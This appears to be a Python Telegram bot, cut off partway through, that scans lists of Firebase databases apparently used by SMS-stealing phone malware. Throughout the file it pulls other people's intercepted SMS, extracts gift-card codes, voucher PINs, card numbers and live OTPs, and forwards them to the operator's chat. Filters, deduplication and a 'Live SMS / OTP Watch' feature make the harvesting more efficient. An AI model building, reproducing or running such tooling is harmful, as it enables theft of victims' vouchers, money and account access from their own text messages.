import os
import re
import sys
import gc
import json
import time
import html
import hashlib
import threading
from collections import deque
from datetime import datetime, timezone, timedelta
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests
from requests.adapters import HTTPAdapter


# ==============================================================================
# 1. ENVIRONMENT, SINGLE-INSTANCE LOCK & HTTP CONNECTION POOLING
# ==============================================================================
BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "").strip()
ADMIN_CHAT_ID = str(os.environ.get("TELEGRAM_CHAT_ID", "")).strip()
CLOUD_FB_URL = os.environ.get("CLOUD_FB_URL", "").strip().rstrip("/")
IS_GITHUB = bool(os.environ.get("GITHUB_ACTIONS"))
IS_RENDER = bool(os.environ.get("RENDER") or os.environ.get("RENDER_SERVICE_ID"))

if not BOT_TOKEN:
    raise RuntimeError("Missing TELEGRAM_BOT_TOKEN environment variable!")

TG_API = f"https://api.telegram.org/bot{BOT_TOKEN}"
IST = timezone(timedelta(hours=5, minutes=30))

STATE_FILE = "catcher_state.json"
DEFAULT_PANELS_FILE = "fb.txt"
PID_LOCK_FILE = "universal_bot.pid"
THREE_HOURS_SEC = 3 * 3600
EIGHT_HOURS_SEC = 8 * 3600
ONLINE_WINDOW_SEC = 300       # Strict 5-minute active window (-120s to +300s)
WATCH_MAX_AGE_SEC = 180       # Live OTP Watch: only messages <= 3 minutes old
CLOUD_SYNC_INTERVAL_SEC = 900 # Periodic cloud backup every 15 minutes

HTTP = requests.Session()
ADAPTER = HTTPAdapter(pool_connections=160, pool_maxsize=160, max_retries=0)
HTTP.mount("https://", ADAPTER)
HTTP.mount("http://", ADAPTER)

STATE_LOCK = threading.RLock()
DEDUP_LOCK = threading.Lock()
ENGINE_RUNNING = False        # Manual start via '▶️ Start Catcher' button
FIRST_SCAN_SEEDED = False
SEEDED_PANELS = set()
SEEDED_WATCH_DEVS = set()

CURRENT_ACTION = "Idle (Press ▶️ Start Catcher)"
LAST_CYCLE_SEC = 0.0
SCAN_COUNT = 0
LAST_CLOUD_SYNC = "Pending"
LAST_CLOUD_SYNC_EP = 0.0

# Globally deduplicated device maps + bounded memory caps
KNOWN_DEVICES = {}            # canon_dev_key -> {"phones": list, "real": bool, "last_active": float}
PANEL_DEV_WATERMARK = {}      # (panel_idx, canon_dev_key) -> (last_key, second_last_key)
ID_TO_PHONES_CACHE = {}       # (panel_url, raw_dev_id) -> list of 10-digit phones
PHONE_LOCATIONS = {}          # phone_or_devid -> set of (panel_url, bucket, raw_dev_id)
PANEL_ETAGS = {}              # panel_url -> ETag string (304 Not Modified RAM saver)

MAX_TRACKED_DEVICES = 30000
MAX_PANEL_DEV_KEYS = 65000
MAX_ID_CACHE = 45000
MAX_PHONE_LOCATIONS = 30000

SEEN_MSG_HASHES = deque(maxlen=250000)
SEEN_MSG_HASH_SET = set()

SEEN_REWARD_CODES = deque(maxlen=250000)
SEEN_REWARD_CODE_SET = set()

WATCH_SEEN_HASHES = deque(maxlen=25000)
WATCH_SEEN_SET = set()
WATCH_RATE_TRACKER = {}       # watch_key -> deque of timestamps (max 5/min flood guard)

PANEL_SKIP_UNTIL = {}         # panel_url -> {"until": epoch_ts, "status": str, "fails": int}
USER_INPUT_MODE = {}          # chat_id -> mode_name
BLOCK_LOGS = deque(maxlen=60)
BRAND_BURST_TRACKER = {}      # brand_group -> deque of timestamps

ALL_MENU_BUTTONS = {
    "▶️ Start Catcher", "🛑 Stop Catcher", "📊 Live Stats",
    "📜 Snipe & Block Logs", "📩 Live SMS / OTP Watch",
    "🔕 Clear Watch", "📈 Top Reward Sites", "🧪 Train Sample",
    "🖥️ Mode: GITHUB (7GB)", "🖥️ Mode: RENDER (512MB)",
    "⭐ VIP Senders", "⚙️ Settings",
    "🔥 Add Firebase Address", "☁️ Set Cloud URL",
    "⏰ Schedule ON/OFF", "🚫 Blocked Senders",
    "📦 Backup & Export", "🔄 Reset Caches", "🔙 Back to Main"
}


def acquire_single_instance_lock():
    """Stops any lingering local/Pydroid/VPS duplicate process before starting."""
    try:
        if os.path.exists(PID_LOCK_FILE):
            with open(PID_LOCK_FILE, "r", encoding="utf-8") as f:
                old_pid = int((f.read() or "0").strip() or 0)
            if old_pid and old_pid != os.getpid():
                try:
                    os.kill(old_pid, 9)
                    time.sleep(0.5)
                except Exception:
                    pass
        with open(PID_LOCK_FILE, "w", encoding="utf-8") as f:
            f.write(str(os.getpid()))
    except Exception:
        pass


# ==============================================================================
# 2. DEFAULT VIP BRANDS, BLOCKED SENDERS, BUCKETS & STRICT REGEX RULES
# ==============================================================================
DEFAULT_VIP = [
    "GYFTR", "GYFTRR", "FLPKRT", "AMAZON", "AMZPAY",
    "WOOHOO", "MYNTRA", "SWIGGY", "ZOMATO", "BKMSHW",
    "TATNEU", "AJIO", "NYKAA", "VIJAYS",
    "CRED", "MNTRA", "BLINKT", "ZEPTO", "CROMAB", "ENCRCL"
]

DEFAULT_BLOCKED = [
    "JIO", "JIOINF", "JIONET", "JIOCMD", "AIRTEL", "VI", "BSNL",
    "HDFCBK", "ICICIB", "SBIINB", "AXISBK", "KOTAKB", "INDUS",
    "YESBNK", "PNBSMS", "BOBTXN", "CANBNK", "UNIONB", "IDFCFB",
    "AUBANK", "KOTAK", "AXIS", "TPNODL", "KISAAN", "ADHAAR",
    "BESCOM", "MSEDCL", "SBICRD", "AMEXIN", "RBLBNK",
    "OLACAB", "OLACBS", "UBERIN", "RAPIDO", "IRCTC",
    "MAKMYT", "GOIBIB", "REDBUS", "IPBMSG", "FCSKAR"
]

TARGET_BUCKETS = (
    "messages", "clients", "devices", "users",
    "All_Users", "All_User", "registeredDevices",
    "Verify_Device", "user_data", "user_sms"
)

IGNORE_DEV_KEYS = {
    "action", "actions", "webhookEvent", "sendSms", "commands",
    "callForwarding", "notification", "broadcast", "stats",
    "bot_catcher_state", "config", "admin", "settings", "metadata",
    "fcm", "tokens", "_panelMeta", "saved_firebases", "tp_security"
}

# Forwarding / admin keys that must NEVER be mistaken for the device's own SIM number
FORWARDING_KEY_FRAGMENTS = (
    "forward", "admin", "owner", "emergency", "target",
    "dest", "receiver", "operator", "support", "master", "redirect"
)

# Priority SIM / device phone keys
REAL_SIM_KEYS = (
    "sim1", "sim2", "phone", "mobile", "simnumber", "devicenumber",
    "phonenumber", "msisdn", "mobilenumber", "sim_1", "sim_2", "number"
)

NOISE_OR_STATUS_KW = (
    "login otp", "is your otp", "otp is", "otp to register", "one time",
    "use otp", "please use this otp", "login code", "verification code",
    "verify your", "do not share", "never share", "reset your password",
    "whatsapp code", "two-step", "2fa", "transaction otp", "debit", "debited",
    "upi txn", "a/c", "account debited", "recharge now", "plan expired",
    "delete your account", "valid for 3 mins", "valid for 5 minutes",
    "received your", "has been received", "order #", "has been cancelled",
    "refund initiated", "refund of rs", "payout amount", "floating cash",
    "pickup order", "open box delivery", "share code", "deposited",
    "payment of rs", "using apay balance", "thanks for registering",
    "ipo request", "रिचार्ज", "पैक", "biometrics", "aadhaar", "pmkisan",
    "under process", "will be delivered", "subscription has been activated",
    "remaining balance", "ending with", "ec bill", "cons#",
    "channel partner", "has been rejected", "refund the amount",
    "daily free reward", "sign in now to", "8incom",
    "booking crn", "crn:", "confirmed for", "ride details",
    "before your pickup", "have a safe journey", "help us serve you better",
    "sharing your feedback", "feedback for the order", "order id:",
    "refund reference number", "swiggy.com/refunds", "you've received rs",
    "via phonepe for txn", "order tracking:", "sorry about your experience",
    "mahagames", "mahagamesinfo", "trade summary", "ledbal", "ssdsecurities",
    "t&c apply", "terms and conditions", "min. rs.", "minimum order",
    "on orders above", "flat rs.150 off", "movie tickets",
    "rummyludo", "comeback present", "cash slots",
    "ekart update", "for shipment", "delivery executive",
    "flipkart issue update", "looking into your concern",
    "unfortunately, we had to cancel", "within 24 hrs as a token of apology",
    "coupon code within 24 hrs",
    "has failed", "transaction failed", "linked to acct", "acct no",
    "ration card", "the otp for", "validating the mobile",
    "thank you for the recharge", "transaction reference id", "via bbps"
)

REWARD_STRONG_KW = (
    "gift card", "gift voucher", "e-gift", "egift", "e-voucher", "evoucher", "voucher code", "card number",
    "reward code", "claim code", "promo code", "coupon code",
    "site credit", "wallet credit", "cashback credited", "added to your wallet",
    "supercoin", "gyftr", "bigcity", "claim your reward",
    "claim your cashback", "redeem your reward", "won a voucher", "won gift",
    "voucher pin", "gift card number", "gift balance", "pay balance",
    "google play recharge code"
)

DEFAULT_WATCH_SAMPLES = [
    "[#] 758499 is your Woohoo verification code. Code is valid for 10 minutes. PUFNw5Cll6a - Woohoo.in",
    "verification code to sign in to woohoo",
    "otp for vijay sales login is"
]

OTP_STRONG_KW = (
    "otp", "one time password", "one-time password", "verification code",
    "login code", "signin", "sign in", "sign-in", "verify your",
    "passcode", "auth code", "security code", "2fa", "<#>"
)
OTP_CODE_RE = re.compile(r"\b\d{4,8}\b")
HEX_HASH_ONLY_RE = re.compile(r"^[0-9a-f]{12,64}$", re.I)

STRICT_DLT_RE = re.compile(r"^[A-Z]{2}-([A-Z]{4,9})-(S|T|G)$")
BODY_SPOOF_RE = re.compile(
    r"(?:^|\n|\|)\s*(?:sender|from|dlt|header|id)\s*[:=-]\s*(?:[A-Z]{2}-)?[A-Z0-9]{4,12}(?:-[STGP])?",
    re.I
)
HIDDEN_CTRL_RE = re.compile(r"[\u200b-\u200f\u202a-\u202e\ufeff]")

AMOUNT_RE = re.compile(r"(?:rs\.?|inr|₹)\s*([0-9]{1,6}(?:,[0-9]{2,3})*(?:\.[0-9]{1,2})?)", re.I)
# Case-preserving regex for mixed-case voucher codes like MSYd9KfNCC8e
CODE_RE = re.compile(r"\b(?=[A-Za-z0-9-]{6,24}\b)(?=[A-Za-z0-9-]*[A-Za-z])(?=[A-Za-z0-9-]*[0-9])[A-Za-z0-9]+(?:-[A-Za-z0-9]+)*\b")
CARD_NUM_RE = re.compile(r"(?:card\s*(?:no|number)|voucher\s*(?:no|number))\s*[:=-]?\s*([0-9]{12,19})", re.I)
PIN_RE = re.compile(r"(?:pin|passcode)\s*[:=-]?\s*([0-9]{4,8})", re.I)
URL_RE = re.compile(
    r"(?:https?://|www\.|\b(?:cutt\.ly|bit\.ly|t\.ly|tinyurl\.com|goo\.gl|fkrt\.it|amzn\.to|g\.co|t\.jio|go\.link|phon\.pe|hace\.go\.link)/)[^\s<>\"']+",
    re.I
)
DEAD_TNC_DOMAINS = ("shrtsms.in",)
ORDER_OR_AWB_RE = re.compile(r"^(?:OD|FN|FMPC|AWB|CRN)\d{8,}$", re.I)
UPI_TXN_ID_RE = re.compile(r"^T\d{16,}$", re.I)
MASKED_NUM_RE = re.compile(r"X{3,}", re.I)
PHONE_RE = re.compile(r"(?:\+?91[\s-]?)?([6-9]\d{9})\b")


# ==============================================================================
# 3. STATE, RAM MONITOR, MODE PROFILES & CLOUD SYNC
# ==============================================================================
def get_ram_mb():
    try:
        if os.path.exists("/proc/self/status"):
            with open("/proc/self/status", "r", encoding="utf-8", errors="ignore") as f:
                for line in f:
                    if line.startswith("VmRSS:"):
                        kb = float(re.sub(r"\D", "", line) or 0)
                        return kb / 1024.0
    except Exception:
        pass
    try:
        import resource
        rss_kb = resource.getrusage(resource.RUSAGE_SELF).ru_maxrss
        return (rss_kb / 1024.0) if sys.platform != "darwin" else (rss_kb / (1024.0 * 1024.0))
    except Exception:
        return 0.0


def default_config():
    default_mode = "RENDER" if IS_RENDER else "GITHUB"
    return {
        "cloud_url": CLOUD_FB_URL,
        "run_mode": default_mode,
        "panels": [],
        "threads": 25 if default_mode == "RENDER" else 85,
        "min_sms": 1,
        "latest_window": 40,
        "dead_block_sec": THREE_HOURS_SEC,
        "min_val": 10.0,
        "mid_val": 50.0,
        "big_val": 250.0,
        "sched_on": False,
        "sched_start": 14,
        "sched_end": 22,
        "max_sms_age_sec": 300,
        "bomber_burst_limit": 3,
        "vip_senders": list(DEFAULT_VIP),
        "blocked_senders": list(DEFAULT_BLOCKED),
        "allow_samples": [
            "e-gift card code amount inr team woohoo",
            "gift card number pin amount inr team woohoo",
            "gift code from value inr powered by gyftr",
            "wallet credit cashback credited gift voucher code",
            "google play recharge code is"
        ],
        "block_samples": [],
        "live_watches": [],
        "watch_samples": list(DEFAULT_WATCH_SAMPLES),
        "watch_mode": "SAMPLE",   # "SAMPLE" (strict sample-only) or "RECENT" (max 5 post-watch SMS)
        "seen_codes": [],
        "recent_rewards_8h": [],
        "last_8h_report_ts": 0.0,
        "site_hits": {},
        "stats": {
            "caught": 0,
            "priority_caught": 0,
            "t1": 0,
            "t2": 0,
            "t3": 0,
            "blocked": 0,
            "skipped_low": 0,
            "stale_skipped": 0,
            "spoof_blocked": 0,
            "dup_skipped": 0
        }
    }


CONFIG = default_config()


def ist_now():
    return datetime.now(IST)


def ist_str():
    return ist_now().strftime("%I:%M:%S %p IST")


def esc(val):
    return html.escape(str(val or ""))


def clean_invisible(text):
    return HIDDEN_CTRL_RE.sub("", str(text or "")).strip()


def normalize_brand_token(raw_input):
    s = clean_invisible(raw_input).upper().strip()
    if s.startswith("DLT:"):
        s = s[4:].strip()
    if "-" in s:
        parts = [p for p in s.split("-") if len(p) >= 4]
        if parts:
            s = parts[0]
    return re.sub(r"[^A-Z0-9]", "", s)


def remember_msg_hash(h):
    with DEDUP_LOCK:
        if h in SEEN_MSG_HASH_SET:
            return False
        if len(SEEN_MSG_HASHES) == SEEN_MSG_HASHES.maxlen:
            oldest = SEEN_MSG_HASHES.popleft()
            SEEN_MSG_HASH_SET.discard(oldest)
        SEEN_MSG_HASHES.append(h)
        SEEN_MSG_HASH_SET.add(h)
        return True


def remember_watch_hash(h):
    with DEDUP_LOCK:
        if h in WATCH_SEEN_SET:
            return False
        if len(WATCH_SEEN_HASHES) == WATCH_SEEN_HASHES.maxlen:
            oldest = WATCH_SEEN_HASHES.popleft()
            WATCH_SEEN_SET.discard(oldest)
        WATCH_SEEN_HASHES.append(h)
        WATCH_SEEN_SET.add(h)
        return True


def remember_reward_code(code_tok):
    raw_tok = str(code_tok or "").strip()
    norm_tok = raw_tok.upper()
    if not norm_tok:
        return False
    with DEDUP_LOCK:
        if norm_tok in SEEN_REWARD_CODE_SET:
            return False
        if len(SEEN_REWARD_CODES) == SEEN_REWARD_CODES.maxlen:
            oldest = SEEN_REWARD_CODES.popleft()
            SEEN_REWARD_CODE_SET.discard(oldest)
        SEEN_REWARD_CODES.append(norm_tok)
        SEEN_REWARD_CODE_SET.add(norm_tok)
    with STATE_LOCK:
        sc = CONFIG.setdefault("seen_codes", [])
        if norm_tok not in sc:
            sc.append(norm_tok)
            if len(sc) > 1200:
                del sc[:-1200]
    return True


def normalize_fb_url(raw_url):
    u = (raw_url or "").strip().rstrip("/")
    if not u:
        return ""
    if not u.startswith("http"):
        u = "https://" + u
    if ".json" in u:
        u = u.split(".json")[0]
    return u.rstrip("/")


def load_local_panels():
    found = []
    if os.path.exists(DEFAULT_PANELS_FILE):
        try:
            with open(DEFAULT_PANELS_FILE, "r", encoding="utf-8", errors="ignore") as f:
                for line in f:
                    for m in re.findall(r"https?://[a-zA-Z0-9._-]+firebaseio\.com", line):
                        nu = normalize_fb_url(m)
                        if nu and nu not in found:
                            found.append(nu)
        except Exception:
            pass
    return found


def save_state():
    global LAST_CLOUD_SYNC, LAST_CLOUD_SYNC_EP
    with STATE_LOCK:
        cutoff = time.time() - EIGHT_HOURS_SEC
        CONFIG["recent_rewards_8h"] = [
            r for r in CONFIG.get("recent_rewards_8h", [])
            if float(r.get("ep", 0)) >= cutoff
        ][-1500:]
        state_copy = dict(CONFIG)
        raw_json = json.dumps(state_copy, ensure_ascii=False, indent=2)
        try:
            with open(STATE_FILE, "w", encoding="utf-8") as f:
                f.write(raw_json)
        except Exception:
            pass

        curl = normalize_fb_url(CLOUD_FB_URL or CONFIG.get("cloud_url"))
        if curl:
            for attempt in range(2):
                try:
                    r = HTTP.put(f"{curl}/bot_catcher_state.json", data=raw_json.encode("utf-8"), timeout=12)
                    if r.status_code == 200:
                        LAST_CLOUD_SYNC = ist_str()
                        LAST_CLOUD_SYNC_EP = time.time()
                        break
                    else:
                        LAST_CLOUD_SYNC = f"Err HTTP {r.status_code}"
                except Exception:
                    LAST_CLOUD_SYNC = "Timeout/Retry"
                    time.sleep(0.5)


def load_state():
    global CONFIG
    loaded = {}
    if os.path.exists(STATE_FILE):
        try:
            with open(STATE_FILE, "r", encoding="utf-8") as f:
                loaded = json.load(f)
        except Exception:
            loaded = {}

    curl = normalize_fb_url(CLOUD_FB_URL or loaded.get("cloud_url"))
    if curl:
        try:
            r = HTTP.get(f"{curl}/bot_catcher_state.json", timeout=10)
            if r.status_code == 200 and isinstance(r.json(), dict):
                loaded = r.json()
        except Exception:
            pass

    base = default_config()
    if isinstance(loaded, dict):
        for k, v in loaded.items():
            if k in base:
                if k == "stats" and isinstance(v, dict):
                    st = dict(base["stats"])
                    st.update(v)
                    base["stats"] = st
                else:
                    base[k] = v

    # Upgrade latest_window to 40 if older config had <= 25
    if int(base.get("latest_window", 40)) < 40:
        base["latest_window"] = 40

    bad_watch_tokens = ALL_MENU_BUTTONS | {
        "WATCH_SAMPLE", "WATCH_OTP_ONLY", "WATCH_RECENT", "WATCH_ALL",
        "CLEAR_WATCH", "TRAIN_ALLOW", "TRAIN_BLOCK", "CLEAR_SAMPLES"
    }
    cleaned_w = [w for w in (base.get("live_watches") or []) if str(w).strip() not in bad_watch_tokens]
    base["live_watches"] = cleaned_w

    if curl:
        base["cloud_url"] = curl

    local_p = load_local_panels()
    merged = []
    for p in (base.get("panels") or []) + local_p:
        np = normalize_fb_url(p)
        if np and np not in merged:
            merged.append(np)
    base["panels"] = merged

    if not base.get("vip_senders"):
        base["vip_senders"] = list(DEFAULT_VIP)
    else:
        base["vip_senders"] = [v for v in base["vip_senders"] if str(v).upper() not in ("PHONPE", "PAYTM", "IPAYTM")]
        for req_vip in ("VIJAYS", "ENCRCL"):
            if req_vip not in base["vip_senders"]:
                base["vip_senders"].append(req_vip)

    if not base.get("allow_samples"):
        base["allow_samples"] = list(default_config()["allow_samples"])

    ws_list = list(base.get("watch_samples") or [])
    for dws in DEFAULT_WATCH_SAMPLES:
        if dws not in ws_list:
            ws_list.insert(0, dws)
    base["watch_samples"] = ws_list

    if base.get("watch_mode") not in ("SAMPLE", "RECENT"):
        base["watch_mode"] = "SAMPLE"

    if not base.get("last_8h_report_ts"):
        base["last_8h_report_ts"] = time.time()

    saved_blk = [str(x).upper() for x in (base.get("blocked_senders") or [])]
    for db in DEFAULT_BLOCKED:
        if db not in saved_blk:
            saved_blk.append(db)
    base["blocked_senders"] = saved_blk

    for saved_c in (base.get("seen_codes") or [])[-1200:]:
        sc_up = str(saved_c).strip().upper()
        if sc_up and sc_up not in SEEN_REWARD_CODE_SET:
            SEEN_REWARD_CODES.append(sc_up)
            SEEN_REWARD_CODE_SET.add(sc_up)

    CONFIG = base


# ==============================================================================
# 4. HARD DLT GATE, ANTI-SPOOF, BURST GUARD & CASE-PRESERVING EXTRACTORS
# ==============================================================================
def hard_dlt_gate(raw_sender, body):
    """Strict gate executed BEFORE any VIP brand or trained sample check."""
    txt = clean_invisible(body)
    if len(txt) < 12:
        return False, "", "TooShort"

    if BODY_SPOOF_RE.search(txt):
        return False, "", "BodySenderSpoof"
    first_line = txt.splitlines()[0].strip() if txt.splitlines() else ""
    if re.match(r"^\[?[A-Z]{2}-[A-Z]{4,9}-[STGP]\]?\s*[:|-]", first_line, re.I):
        return False, "", "FakeHeaderPrefixSpoof"

    s = re.sub(r"\s+", "", clean_invisible(raw_sender)).upper()
    if not s or "+" in s or any(ch.isdigit() for ch in s):
        return False, "", "NonDLT_Number"
    if s.endswith("-P"):
        return False, "", "PromoHeader(-P)"

    m = STRICT_DLT_RE.match(s)
    if not m:
        return False, "", "InvalidDLT_Format"

    return True, m.group(1), "DLT_VERIFIED"


def check_bomber_burst(brand, limit_per_window):
    now_t = time.time()
    dq = BRAND_BURST_TRACKER.setdefault(brand, deque(maxlen=40))
    while dq and (now_t - dq[0]) > 60.0:
        dq.popleft()
    dq.append(now_t)
    return len(dq) > limit_per_window


def extract_amount(text):
    best = None
    for m in AMOUNT_RE.finditer(text or ""):
        raw = m.group(1).replace(",", "").strip()
        try:
            v = float(raw)
            if v > 0 and (best is None or v > best):
                best = v
        except Exception:
            pass
    return best


def extract_pin(text):
    txt = clean_invisible(text)
    no_url_txt = URL_RE.sub(" ", txt)
    pin_m = PIN_RE.search(no_url_txt)
    return pin_m.group(1).strip() if pin_m else ""


def extract_codes_and_cards(text):
    """Extracts voucher codes preserving exact original case (e.g. MSYd9KfNCC8e)."""
    txt = clean_invisible(text)
    no_url_txt = URL_RE.sub(" ", txt)
    codes = []
    seen_upper = set()

    for m in CODE_RE.finditer(no_url_txt):
        orig_tok = m.group(0).strip()
        up_tok = orig_tok.upper()
        if (
            up_tok.startswith(("INR", "RS", "NUMBER"))
            or up_tok.endswith(("ADDED", "CREDITED", "DEBITED"))
            or MASKED_NUM_RE.search(up_tok)
            or ORDER_OR_AWB_RE.match(up_tok)
            or UPI_TXN_ID_RE.match(up_tok)
            or up_tok in seen_upper
        ):
            continue
        seen_upper.add(up_tok)
        codes.append(orig_tok)

    card_m = CARD_NUM_RE.search(no_url_txt)
    items = codes[:4]
    if card_m:
        c_val = card_m.group(1).strip()
        if not MASKED_NUM_RE.search(c_val) and c_val.upper() not in seen_upper:
            items.append(c_val)
    return items


def extract_links(text):
    """Extracts usable redeem links while filtering dead DLT TnC links like shrtsms.in."""
    out = []
    for u in URL_RE.findall(text or ""):
        cu = u.rstrip(".,);]}>\"'")
        low_u = cu.lower()
        if any(dom in low_u for dom in DEAD_TNC_DOMAINS):
            continue
        if cu and cu not in out:
            out.append(cu)
    return out[:4]


def normalize_sms_template(text):
    t = clean_invisible(text).lower()
    t = URL_RE.sub("<URL>", t)
    t = AMOUNT_RE.sub("<AMT>", t)
    t = CARD_NUM_RE.sub("card:<CARD>", t)
    t = PIN_RE.sub("pin:<PIN>", t)
    t = CODE_RE.sub("<CODE>", t)
    t = re.sub(r"\b\d{4,}\b", "<NUM>", t)
    t = re.sub(r"\s+", " ", t).strip()
    return t


def matches_trained_sample(body, sample):
    if not body or not sample:
        return False
    nb = normalize_sms_template(body)
    ns = normalize_sms_template(sample)
    if len(ns) >= 12 and ns == nb:
        return True
    s_toks = re.findall(r"[a-z<>]{3,}", ns)
    b_toks = set(re.findall(r"[a-z<>]{3,}", nb))
    if len(s_toks) < 3:
        sp = clean_invisible(sample).lower()
        return len(sp) >= 10 and sp in clean_invisible(body).lower()
    return (sum(1 for w in s_toks if w in b_toks) / float(len(s_toks))) >= 0.72


PUSH_CHARS = "-0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_abcdefghijklmnopqrstuvwxyz"


def decode_firebase_push_ts(push_key):
    k = str(push_key or "").strip()
    if len(k) < 8 or not k.startswith("-"):
        return None
    ts_ms = 0
    for ch in k[:8]:
        idx = PUSH_CHARS.find(ch)
        if idx < 0:
            return None
        ts_ms = ts_ms * 64 + idx
    ep = ts_ms / 1000.0
    return ep if 1700000000 < ep < (time.time() + 300) else None


INLINE_DT_PATTERNS = (
    (re.compile(r"\b(\d{1,2}\s+[A-Za-z]{3},?\s+20\d{2}\s+\d{1,2}:\d{2}(?::\d{2})?\s*(?:AM|PM))\b", re.I), ("%d %b, %Y %I:%M %p", "%d %b %Y %I:%M %p", "%d %b, %Y %I:%M:%S %p", "%d %b %Y %I:%M:%S %p")),
    (re.compile(r"\b([A-Za-z]{3}\s+\d{1,2},?\s+20\d{2},?\s+\d{1,2}:\d{2}(?::\d{2})?\s*(?:AM|PM))\b", re.I), ("%b %d %Y, %I:%M %p", "%b %d, %Y %I:%M %p", "%b %d %Y %I:%M %p", "%b %d, %Y, %I:%M %p")),
    (re.compile(r"\b(\d{2}[-/]\d{2}[-/]20\d{2}\s+\d{1,2}:\d{2}(?::\d{2})?(?:\s*(?:AM|PM))?)\b", re.I), ("%d-%m-%Y %H:%M:%S", "%d/%m/%Y %H:%M:%S", "%d-%m-%Y %H:%M", "%d/%m/%Y %H:%M", "%d-%m-%Y %I:%M %p", "%d/%m/%Y %I:%M %p")),
    (re.compile(r"\b(20\d{2}[-/]\d{2}[-/]\d{2}\s+\d{1,2}:\d{2}(?::\d{2})?)\b", re.I), ("%Y-%m-%d %H:%M:%S", "%Y/%m/%d %H:%M:%S", "%Y-%m-%d %H:%M"))
)


def parse_inline_body_dt(body_txt):
    t = clean_invisible(body_txt)
    for rx, fmts in INLINE_DT_PATTERNS:
        m = rx.search(t)
        if m:
            cand = re.sub(r"\s+", " ", m.group(1)).strip()
            for fmt in fmts:
                try:
                    return datetime.strptime(cand, fmt).replace(tzinfo=IST).timestamp()
                except Exception:
                    continue
    return None


def parse_sms_timestamp(msg_obj, push_key="", dev_obj=None):
    caught_now = ist_now().strftime("%d %b %Y, %I:%M:%S %p IST")
    if not isinstance(msg_obj, dict):
        return None, "Live New SMS (No DB Timestamp)", caught_now

    raw_ts = None
    for fld in (
        "timestamp", "time", "date", "received_at", "created_at",
        "sent_at", "sms_time", "dt", "ts", "time_stamp", "date_time",
        "date_sent", "dateSent", "smsDate", "receivedTime", "receivedDate",
        "timeMillis", "createdAt", "sms_date", "received", "millis",
        "date_ms", "time_ms", "Date", "Time"
    ):
        val = msg_obj.get(fld)
        if val not in (None, "", 0, False):
            raw_ts = val
            break

    now_ep = time.time()
    parsed_ep = None
    ts_s = str(raw_ts).strip() if raw_ts is not None else ""

    if ts_s:
        if re.fullmatch(r"\d{10,13}", ts_s):
            num = int(ts_s)
            parsed_ep = (num / 1000.0) if num > 10**11 else float(num)
        else:
            fmts = (
                "%Y-%m-%d %H:%M:%S", "%d-%m-%Y %H:%M:%S", "%d/%m/%Y %H:%M:%S",
                "%Y-%m-%dT%H:%M:%S", "%Y-%m-%dT%H:%M:%SZ",
                "%d-%m-%Y %I:%M:%S %p", "%d/%m/%Y %I:%M:%S %p",
                "%Y-%m-%d %I:%M:%S %p", "%b %d, %Y %I:%M:%S %p", "%d %b %Y %H:%M:%S",
                "%d %b, %Y %I:%M %p", "%d %b %Y %I:%M %p"
            )
            for fmt in fmts:
                try:
                    parsed_ep = datetime.strptime(ts_s[:26].strip(), fmt).replace(tzinfo=IST).timestamp()
                    break
                except Exception:
                    continue

    if not parsed_ep and push_key:
        parsed_ep = decode_firebase_push_ts(push_key)

    if not parsed_ep:
        bdy_txt = msg_obj.get("body") or msg_obj.get("message") or msg_obj.get("msg") or msg_obj.get("text") or ""
        parsed_ep = parse_inline_body_dt(bdy_txt)

    if not parsed_ep and isinstance(dev_obj, dict):
        for dtk in ("lastSeen", "last_seen", "updatedAt", "lastActive"):
            dep = to_epoch(dev_obj.get(dtk))
            if dep and 1700000000 < dep < (now_ep + 300):
                parsed_ep = dep
                break

    if parsed_ep and 1700000000 < parsed_ep < (now_ep + 300):
        age = max(0, int(now_ep - parsed_ep))
        if age < 60:
            age_lbl = f"{age}s ago"
        elif age < 3600:
            age_lbl = f"{age // 60}m {age % 60}s ago"
        else:
            age_lbl = f"{age // 3600}h {(age % 3600) // 60}m ago"
        sms_dt_str = datetime.fromtimestamp(parsed_ep, IST).strftime("%d %b %Y, %I:%M:%S %p IST")
        return age, f"{sms_dt_str} ({age_lbl})", caught_now

    if ts_s:
        return None, ts_s[:28], caught_now
    return None, "Live New SMS (No DB Timestamp)", caught_now


def add_block_log(sender, reason, body, phone="", is_near_miss=False):
    with STATE_LOCK:
        st = CONFIG.setdefault("stats", {})
        st["blocked"] = st.get("blocked", 0) + 1
        if "Spoof" in reason:
            st["spoof_blocked"] = st.get("spoof_blocked", 0) + 1
        if is_near_miss:
            BLOCK_LOGS.append({
                "time": ist_now().strftime("%H:%M:%S"),
                "sender": clean_invisible(sender or "UNKNOWN")[:24],
                "phone": clean_invisible(phone or "Unknown")[:32],
                "reason": reason[:44],
                "body": re.sub(r"\s+", " ", clean_invisible(body))[:160]
            })


def classify_brand_sms(raw_sender, body):
    ok_dlt, brand, gate_reason = hard_dlt_gate(raw_sender, body)
    if not ok_dlt:
        return "BLOCK", 0, False, None, [], [], gate_reason

    txt = clean_invisible(body)
    low = txt.lower()

    with STATE_LOCK:
        vip_set = set(str(x).upper() for x in CONFIG.get("vip_senders", []))
        blk_set = set(str(x).upper() for x in CONFIG.get("blocked_senders", []))
        allow_samples = list(CONFIG.get("allow_samples", []))
        block_samples = list(CONFIG.get("block_samples", []))
        min_val = float(CONFIG.get("min_val", 10.0))
        mid_val = float(CONFIG.get("mid_val", 50.0))
        big_val = float(CONFIG.get("big_val", 250.0))
        burst_lim = int(CONFIG.get("bomber_burst_limit", 3))

    trained_allow = any(matches_trained_sample(txt, s) for s in allow_samples)

    if any(matches_trained_sample(txt, b_pat) for b_pat in block_samples):
        return "BLOCK", 0, False, None, [], [], "TrainedBlockSample"
    if any(n_kw in low for n_kw in NOISE_OR_STATUS_KW):
        return "BLOCK", 0, False, None, [], [], "OTP/Status/BillNoise"

    # Smart AND-condition for UPI P2P transfers (blocks PhonePe/Paytm UPI money-received without blocking gift cards)
    has_received_from = ("received from" in low or "you've received rs" in low)
    has_upi_sig = any(u in low for u in ("via phonepe", "via paytm", "via gpay", "for txn", "upi ref", "upi txn")) or bool(re.search(r"\bT\d{16,}\b", txt))
    has_gift_word = any(g in low for g in ("gift card", "gift voucher", "voucher code", "recharge code", "pin"))
    if has_received_from and has_upi_sig and not has_gift_word:
        return "BLOCK", 0, False, None, [], [], "UPI_Transfer_Noise"

    if not trained_allow and brand in blk_set:
        return "BLOCK", 0, False, None, [], [], f"BlockedBrand:{brand}"

    amt = extract_amount(txt)
    payloads = extract_codes_and_cards(txt)
    links = extract_links(txt)

